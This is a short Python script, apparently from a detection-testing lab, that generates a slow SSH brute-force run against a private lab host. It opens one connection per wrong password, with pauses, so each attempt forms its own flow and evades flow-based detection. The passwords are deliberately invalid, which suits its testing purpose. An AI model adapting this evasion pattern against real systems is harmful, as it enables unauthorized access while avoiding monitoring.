"""Evasion: brute force SSH low-and-slow, satu percobaan per koneksi.

Berbeda dari hydra (yang menumpuk beberapa percobaan dalam satu koneksi TCP,
sehingga jumlah flow kecil), skrip ini membuka SATU koneksi SSH baru per percobaan
kata sandi dengan jeda panjang. Dengan begitu tiap percobaan = satu flow, menyebar
lintas jendela waktu, dan jumlah flow terkontrol (target >=50).

Env:
  N       jumlah percobaan (default 60)
  WAIT    jeda detik antar percobaan (default 3.0)
  USER    akun sasaran (default labuser)
"""
import os, time, socket
import paramiko

TARGET = "172.30.0.10"
N = int(os.getenv("N", "60"))
WAIT = float(os.getenv("WAIT", "3.0"))
USER = os.getenv("USER", "labuser")
print(f"slow brute mulai: {N} percobaan, jeda {WAIT}s, akun {USER}", flush=True)
ok = 0
for i in range(N):
    try:
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect(TARGET, username=USER, password=f"wrongpass-{i:04d}", timeout=5,
                  allow_agent=False, look_for_keys=False, banner_timeout=5, auth_timeout=5)
        c.close()
    except paramiko.AuthenticationException:
        ok += 1  # koneksi sampai ke auth (yang diharapkan): satu flow terbentuk
    except (socket.error, paramiko.SSHException):
        pass
    time.sleep(WAIT)
print(f"slow brute selesai: {ok}/{N} percobaan mencapai autentikasi", flush=True)
